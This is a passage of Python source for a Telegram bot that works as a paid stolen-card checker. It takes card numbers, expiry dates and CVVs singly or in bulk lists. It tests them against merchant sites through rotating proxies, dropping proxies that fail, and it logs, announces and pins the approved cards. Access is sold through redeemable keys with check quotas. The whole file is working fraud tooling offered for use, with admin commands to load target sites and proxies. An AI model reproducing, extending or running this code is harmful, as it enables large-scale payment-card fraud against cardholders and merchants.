        return await update.message.reply_text(f"No sites. /addsites (stored in {SITES_FILE})")

    remove_dead = bool(context.args and context.args[0].lower() in ("del", "-d", "remove"))

    status = await update.message.reply_text(f"🌐 Checking {len(items)} sites...")
    sem = asyncio.Semaphore(10)
    results = []

    async def worker(s):
        async with sem:
            results.append(await check_one_site(s))

    await asyncio.gather(*[worker(s) for s in items])
    results.sort(key=lambda x: (not x[1], x[3] or 9999))

    alive = sum(1 for r in results if r[1])
    lines = [f"🌐 Site health: {alive}/{len(results)} alive" +
             ("  🗑 del mode ON" if remove_dead else "") + "\n"]
    for site, ok, info, ms in results:
        lines.append(f"{'✅' if ok else '❌'} {urlparse(site).netloc} — {info}"
                     + (f" ({ms}ms)" if ms else ""))

    removed = 0
    if remove_dead:
        for site, ok, _info, _ms in results:
            if not ok:
                SITES.remove(site)
                removed += 1

    text = "\n".join(lines)
    if removed:
        text += f"\n\n🗑 Removed {removed} dead sites ({len(SITES)} remaining)."

    if len(text) > 4000:
        buf = io.BytesIO(text.encode())
        buf.name = "site_report.txt"
        return await update.message.reply_document(buf, caption=f"🌐 {alive}/{len(results)} alive")
    await edit_safely(status, text)


# ══════════════════════════════════════════════ proxy commands (admin)

async def cmd_addpxys(update, context):
    """Bulk add proxies — 3 input modes (same as /addsites)."""
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    msg = update.message

    # mode 3: .txt source
    content = await get_txt_content(msg)
    if content is not None:
        added, dup = add_proxies_from_text(content)
        text = f"✅ Added {added} proxies ({len(PROXIES)} total in {PROXIES_FILE})."
        if dup:
            text += f"\n⚠️ {dup} duplicates/invalid skipped."
        await msg.reply_text(text + f"\n\n/chkpxys to health-check.")
        return

    # mode 1: inline args
    raw = " ".join(context.args or []).strip()
    if raw:
        added, dup = add_proxies_from_text(raw)
        text = f"✅ Added {added} proxies ({len(PROXIES)} total in {PROXIES_FILE})."
        if dup:
            text += f"\n⚠️ {dup} duplicates/invalid skipped."
        await msg.reply_text(text + f"\n\n/chkpxys to health-check.")
        return

    # mode 2: prompt for the next message
    context.user_data["awaiting"] = "proxies"
    await msg.reply_text(
        "🕶 Send the proxies now — *one per line* (comma/space separated also works),\n"
        "or upload a `.txt` file with them.\n\n"
        "Formats: `ip:port` | `user:pass@ip:port` | `http(s)://…` | `socks5://…`\n"
        "_(Send any other command to cancel)_",
        parse_mode="Markdown")


async def cmd_addpxy(update, context):
    """Single-proxy legacy command (kept as alias; supports multi too)."""
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    raw = " ".join(context.args or []).strip()
    if not raw:
        return await update.message.reply_text(
            "Usage: /addpxy ip:port | user:pass@ip:port\nBulk: /addpxys")
    added = dup = 0
    for token in re.split(r"[,\s]+", raw):
        if not token:
            continue
        if PROXIES.add(token):
            added += 1
        else:
            dup += 1
    text = f"✅ Added {added} proxies ({len(PROXIES)} total in {PROXIES_FILE})."
    if dup:
        text += f"\n⚠️ {dup} duplicates skipped."
    await update.message.reply_text(text)


async def check_one_proxy(proxy: str):
    t0 = time.monotonic()
    try:
        async with httpx.AsyncClient(proxy=proxy, timeout=10.0, follow_redirects=True) as c:
            r = await c.get("https://api.ipify.org?format=json")
            ip = r.json().get("ip", "?")
        return proxy, True, f"IP {ip}", int((time.monotonic() - t0) * 1000)
    except Exception as e:
        return proxy, False, str(e)[:60], None


async def cmd_chkpxys(update, context):
    """Health-check ALL proxies. /chkpxys del also removes dead ones.
    (/pxy is an alias.)"""
    if not is_admin(update.effective_user.id):
        return await update.message.reply_text("⛔ Admin only.")
    items = PROXIES.all()
    if not items:
        return await update.message.reply_text(f"No proxies. /addpxys (stored in {PROXIES_FILE})")

    remove_dead = bool(context.args and context.args[0].lower() in ("del", "-d", "remove"))

    status = await update.message.reply_text(f"🕶 Checking {len(items)} proxies...")
    sem = asyncio.Semaphore(10)
    results = []

    async def worker(p):
        async with sem:
            results.append(await check_one_proxy(p))

    await asyncio.gather(*[worker(p) for p in items])
    results.sort(key=lambda x: (not x[1], x[3] or 9999))

    alive = sum(1 for r in results if r[1])
    lines = [f"🕶 Proxy health: {alive}/{len(results)} alive" +
             ("  🗑 del mode ON" if remove_dead else "") + "\n"]
    for proxy, ok, info, ms in results:
        tag = urlparse(proxy).netloc or proxy
        lines.append(f"{'✅' if ok else '❌'} {tag} — {info}" + (f" ({ms}ms)" if ms else ""))

    removed = 0
    if remove_dead:
        for proxy, ok, _info, _ms in results:
            if not ok:
                PROXIES.remove(proxy)
                removed += 1

    text = "\n".join(lines)
    if removed:
        text += f"\n\n🗑 Removed {removed} dead proxies ({len(PROXIES)} remaining)."

    if len(text) > 4000:
        buf = io.BytesIO(text.encode())
        buf.name = "proxy_report.txt"
        return await update.message.reply_document(buf, caption=f"🕶 {alive}/{len(results)} alive")
    await edit_safely(status, text)


# ══════════════════════════════════════════════ check commands (plan-gated)

async def do_single_check(msg, cc, mon, year, cvv, site, context):
    progress_msg = await msg.reply_text(f"⚡ Checking {cc[-4:]}...")

    async def progress(text):
        await edit_safely(progress_msg, f"⚡ Checking {cc[-4:]}...\n{text}")

    result = await check_card(site, cc, mon, year, cvv, pick_proxy(), progress)
    record_result(result)

    uid = msg.from_user.id
    consume_check(uid, result["status"])
    remaining = get_remaining(uid)
    rem = "" if remaining == float("inf") else f"\n💳 Checks left: {remaining}"

    pxy = f"\n🕶 {urlparse(result['proxy']).netloc}" if result.get("proxy") else ""
    await edit_safely(
        progress_msg,
        f"{RESULT_EMOJI.get(result['status'],'❓')} *{result['status']}*\n"
        f"💳 `{result['card']}`\n🌐 {urlparse(site).netloc}{pxy}\n"
        f"ℹ️ {result['detail']}{rem}",
        parse_mode="Markdown",
    )
    if result["status"] in CHARGED_STATUSES:
        log_approved(result)
        await announce_and_pin(context.bot, msg.chat_id, result)


@busy_guard
async def cmd_sh(update, context):
    err = access_error(update.effective_user.id)
    if err:
        return await update.message.reply_text(err)

    parsed = parse_line(" ".join(context.args or []).strip())
    if not parsed:
        return await update.message.reply_text(
            "Usage: /sh cc|mm|yy|cvv\n       /sh cc|mm|yy|cvv|https://site.com")
    cc, mon, year, cvv, site = parsed
    site = site or pick_site()
    if not site:
        return await update.message.reply_text(f"⚠️ No site set. /addsites first. (sites: {SITES_FILE})")
    await do_single_check(update.message, cc, mon, year, cvv, site, context)


@busy_guard
async def cmd_msh(update, context):
    err = access_error(update.effective_user.id)
    if err:
        return await update.message.reply_text(err)

    msg = update.message
    run_uid = update.effective_user.id

    content = await get_txt_content(msg)
    if content is None:
        return await msg.reply_text(
            "Usage: /msh — reply to a .txt, or send the .txt with /msh as caption.\n"
            "Line: cc|mm|yy|cvv or cc|mm|yy|cvv|https://site.com")

    cards = [p for p in (parse_line(l) for l in content.splitlines() if l.strip()) if p]
    if not cards:
        return await msg.reply_text("❌ No valid cards found.\nLine: cc|mm|yy|cvv")

    if MSH_LIMIT and len(cards) > MSH_LIMIT:
        await msg.reply_text(f"⚠️ {len(cards)} cards — running first {MSH_LIMIT}. "
                             f"(MSH_LIMIT env to change; 0 = unlimited)")
        cards = cards[:MSH_LIMIT]

    # plan gate: needs enough checks for the whole run
    remaining = get_remaining(run_uid)
    if remaining != float("inf") and len(cards) > remaining:
        return await msg.reply_text(
            f"⚠️ {len(cards)} cards but only {remaining} checks left.\n"
            f"Redeem a bigger key or trim your list. (/myinfo)")

    if not len(SITES) and any(c[4] is None for c in cards):
        return await msg.reply_text("⚠️ Lines with no site and no default site set. /addsites first.")

    chat_id = msg.chat_id
    total = len(cards)
    run_start = time.monotonic()

    # per-run rotation bags: every site/proxy used exactly once per cycle
    site_picker, proxy_picker, proxy_bag = build_run_pickers()

    async def run_cards():
        status_msg = await msg.reply_text(f"🚀 MASS CHECK\n━━━━━━━━━━━━  0/{total} (0%)")
        results = []
        active = 0
        lock = asyncio.Lock()
        state = {"done": 0, "last_edit": 0.0, "last_line": "starting..."}
        sem = asyncio.Semaphore(MSH_CONCURRENCY)
        proxy_strikes = {}

        # ---------- progress renderer ----------
        def bar(done: int, width: int = 20) -> str:
            filled = int(width * done / total) if total else 0
            return "█" * filled + "●" * (width - filled)

        async def render_progress():
            now = time.monotonic()
            elapsed = now - run_start
            done = state["done"]
            rate = done / elapsed if elapsed > 0 else 0
            eta = (total - done) / rate if rate > 0 and done > 0 else 0

            counts = {}
            for r in results:
                counts[r["status"]] = counts.get(r["status"], 0) + 1

            remaining_checks = get_remaining(run_uid)
            rem = ("" if remaining_checks == float("inf")
                   else f"\n💳 Plan checks left: {remaining_checks}")

            text = (
                f"🚀 MASS CHECK\n"
                f"━━━{bar(done)}━━━  {done}/{total} ({100*done//total if total else 0}%)\n"
                f"⏱ Elapsed {fmt_dur(elapsed)}"
                + (f" | ETA {fmt_dur(eta)}" if done else "") + "\n"
                f"✅ {counts.get('APPROVED',0)}  "
                f"❌ {counts.get('DECLINED',0)}  "
                f"🔐 {counts.get('3DS',0)}  "
                f"⏱ {counts.get('TIMEOUT',0)}  "
                f"⚠️ {counts.get('ERROR',0)}\n"
                f"🧵 Active: {active} | 🕶 Proxies: {len(PROXIES)} | 🌐 Sites: {len(SITES)}"
                f"{rem}\n"
                f"{state['last_line'][:80]}"
            )
            await edit_safely(status_msg, text)
            state["last_edit"] = now

        async def progress_loop():
            """Renders every 5s regardless of worker pace."""
            while True:
                await asyncio.sleep(5)
                async with lock:
                    if state["done"] >= total:
                        return
                    await render_progress()

        progress_task = asyncio.create_task(progress_loop())

        async def ban_proxy_if_dead(proxy, why=""):
            """3 transport-level strikes within this run = removed from rotation."""
            if not proxy:
                return
            proxy_strikes[proxy] = proxy_strikes.get(proxy, 0) + 1
            if proxy_strikes[proxy] >= PROXY_FAIL_STRIKES and proxy_bag:
                proxy_bag.remove(proxy)
                state["last_line"] = (f"🕶 banned dead proxy "
                                       f"{urlparse(proxy).netloc} {why}")

        # ---------- workers ----------
        async def worker(card):
            nonlocal active
            cc, mon, year, cvv, site = card
            site = site or site_picker()    # inline per-line site stays fixed;
                                           # otherwise bag rotation per card
            proxy = proxy_picker()         # bag rotation per card

            if not site:
                res = {"status": "ERROR", "card": f"{cc}|{mon:02d}|{year:02d}|{cvv}",
                       "site": "?", "proxy": proxy, "detail": "no site",
                       "transport_fail": False}
            else:
                active += 1
                try:
                    res = await check_card(site, cc, mon, year, cvv, proxy)
                    if res.get("transport_fail") and res.get("proxy"):
                        await ban_proxy_if_dead(res["proxy"], "(conn err)")
                finally:
                    active -= 1

            async with lock:
                results.append(res)
                state["done"] += 1
                # headline ticker: surface latest interesting result
                if res["status"] in ("APPROVED", "3DS"):
                    state["last_line"] = (f"✔️ {res['card']} {res['status']} "
                                          f"— {res['detail']}")
                elif res["status"] == "ERROR":
                    state["last_line"] = f"⚠️ {res['card']} {res['detail']}"
                # instant render on milestones; loop covers the 5s cadence
                if state["done"] == total or state["done"] % 25 == 0:
                    await render_progress()

            record_result(res)
            consume_check(run_uid, res["status"])
            if res["status"] in CHARGED_STATUSES:
                log_approved(res)
                await announce_and_pin(context.bot, chat_id, res)

        await asyncio.gather(*[worker(c) for c in cards])
        await progress_task   # let renderer exit cleanly

        # ---------- finish ----------
        counts = {}
        for r in results:
            counts[r["status"]] = counts.get(r["status"], 0) + 1
        summary = " | ".join(f"{RESULT_EMOJI.get(k,'❓')}{k}: {v}" for k, v in sorted(counts.items()))

        await edit_safely(
            status_msg,
            f"🏁 DONE — {total} cards in {fmt_dur(time.monotonic() - run_start)}\n"
            f"━━━{bar(total)}━━━  {total}/{total} (100%)\n{summary}")

        remaining_after = get_remaining(run_uid)
        rem_note = "" if remaining_after == float("inf") else f"\n💳 Checks left: {remaining_after}"

        lines = [result_to_line(r) for r in results]
        if total <= 10:
            await context.bot.send_message(chat_id, "\n".join(lines) + rem_note)
        else:
            buf = io.BytesIO(("\n".join(lines) + rem_note).encode())
            buf.name = "results.txt"
            await context.bot.send_document(
                chat_id, buf,
                caption=f"🏁 Results — {total} cards\n{summary}{rem_note}")

        approved = [result_to_line(r) for r in results if r["status"] in ("APPROVED", "3DS")]
        if approved:
            buf = io.BytesIO("\n".join(approved).encode())
            buf.name = "approved.txt"
            await context.bot.send_document(
                chat_id, buf, caption=f"✅ Approved/3DS ({len(approved)})")

    asyncio.create_task(run_cards())


# ══════════════════════════════════════════════ misc

async def cmd_start(update, context):
    await update.message.reply_text(HELP_TEXT)


async def cmd_stats(update, context):
    t = STATS["totals"]
    active = sum(1 for u in USERS.values()
                 if time.time() < u.get("expires", 0) and u.get("checks", 0) > 0)
    await update.message.reply_text(
        f"📊 Totals\n"
        f"Checks: {STATS['total_checks']}\n"
        f"✅ Approved: {t.get('APPROVED',0)}  🔐 3DS: {t.get('3DS',0)}\n"
        f"❌ Declined: {t.get('DECLINED',0)}  ⏱ Timeout: {t.get('TIMEOUT',0)}  ⚠️ Errors: {t.get('ERROR',0)}\n\n"
        f"🌐 {len(SITES)} sites ({SITES_FILE})\n"
        f"🕶 {len(PROXIES)} proxies ({PROXIES_FILE})\n"
        f"🎟 Keys: {len(KEYS)} ({sum(1 for k in KEYS if not k['redeemed_by'])} unused)\n"
        f"👥 Users with active plans: {active}\n"
        f"⚙️ limit={MSH_LIMIT or '∞'} conc={MSH_CONCURRENCY} pin={PIN_APPROVED} "
        f"strikes={PROXY_FAIL_STRIKES}")


async def handle_plain_text(update, context):
    """Routes: (1) pending bulk-add input, then (2) plain card text."""
    msg = update.message
    if not msg or not msg.text:
        return

    # ---- (1) awaiting bulk-add from /addsites or /addpxys ----
    awaiting = context.user_data.get("awaiting")
    if awaiting:
        context.user_data["awaiting"] = None
        if awaiting == "sites":
            added, dup = add_sites_from_text(msg.text)
            text = f"✅ Added {added} sites ({len(SITES)} total in {SITES_FILE})."
            if dup:
                text += f"\n⚠️ {dup} duplicates/invalid skipped."
            await msg.reply_text(text + f"\n\n/sites to view, /chksites to health-check.")
        else:
            added, dup = add_proxies_from_text(msg.text)
            text = f"✅ Added {added} proxies ({len(PROXIES)} total in {PROXIES_FILE})."
            if dup:
                text += f"\n⚠️ {dup} duplicates/invalid skipped."
            await msg.reply_text(text + "\n\n/chkpxys to health-check.")
        return

    # ---- (2) plain card text → single check (plan-gated) ----
    if access_error(update.effective_user.id):
        return
    parsed = parse_line(msg.text)
    if not parsed:
        return
    if context.user_data.get("busy"):
        return await msg.reply_text("⏳ Busy — wait for current check.")
    context.user_data["busy"] = True
    try:
        cc, mon, year, cvv, site = parsed
        site = site or pick_site()
        if not site:
            return await msg.reply_text("⚠️ No site set. /addsites first.")
        await do_single_check(msg, cc, mon, year, cvv, site, context)
    finally:
        context.user_data["busy"] = False


async def handle_document(update, context):
    """Documents without a command caption:
    (1) answer a pending /addsites or /addpxys prompt,
    (2) otherwise hint at proper usage."""
    msg = update.message
    if not msg or not msg.document:
        return

    awaiting = context.user_data.get("awaiting")
    content = await get_txt_content(msg)

    if awaiting and content is not None:
        context.user_data["awaiting"] = None
        if awaiting == "sites":
            added, dup = add_sites_from_text(content)
            text = f"✅ Added {added} sites ({len(SITES)} total in {SITES_FILE})."
            if dup:
                text += f"\n⚠️ {dup} duplicates/invalid skipped."
            await msg.reply_text(text + f"\n\n/sites to view, /chksites to health-check.")
        else:
            added, dup = add_proxies_from_text(content)
            text = f"✅ Added {added} proxies ({len(PROXIES)} total in {PROXIES_FILE})."
            if dup:
                text += f"\n⚠️ {dup} duplicates/invalid skipped."
            await msg.reply_text(text + "\n\n/chkpxys to health-check.")
        return

    if not (msg.document.file_name or "").lower().endswith(".txt"):
        await msg.reply_text("⚠️ Send a .txt file.")
        return
    # .txt with no caption and no pending state — guide the user
    await msg.reply_text(
        "ℹ️ To use this file:\n"
        "• re-upload it with caption `/msh` for cards\n"
        "• re-upload with caption `/addsites` or `/addpxys`\n"
        "• or reply to it with one of those commands")


# ══════════════════════════════════════════════ main

def main():
    if not BOT_TOKEN:
        raise SystemExit("❌ BOT_TOKEN not set — get one from @BotFather")
    app = (Application.builder()
           .token(BOT_TOKEN)
           .concurrent_updates(128)      # stays responsive during huge /msh runs
           .build())

    for name, fn in [
        ("start", cmd_start), ("help", cmd_start),
        # keys / access
        ("key", cmd_key), ("keys", cmd_keys), ("delkey", cmd_delkey),
        ("redeem", cmd_redeem), ("myinfo", cmd_myinfo),
        # sites (admin)
        ("addsites", cmd_addsites), ("addsite", cmd_addsite),
        ("delsite", cmd_delsite), ("sites", cmd_sites),
        ("chksites", cmd_chksites),
        # proxies (admin)
        ("addpxys", cmd_addpxys), ("addpxy", cmd_addpxy),
        ("chkpxys", cmd_chkpxys), ("pxy", cmd_chkpxys),        # aliases
        # checks
        ("sh", cmd_sh), ("msh", cmd_msh),
        # misc
        ("stats", cmd_stats),
    ]:
        app.add_handler(CommandHandler(name, fn))

    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_plain_text))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    print("Bot running (long polling)...")
    app.run_polling(allowed_updates=["message"])


if __name__ == "__main__":
    main()
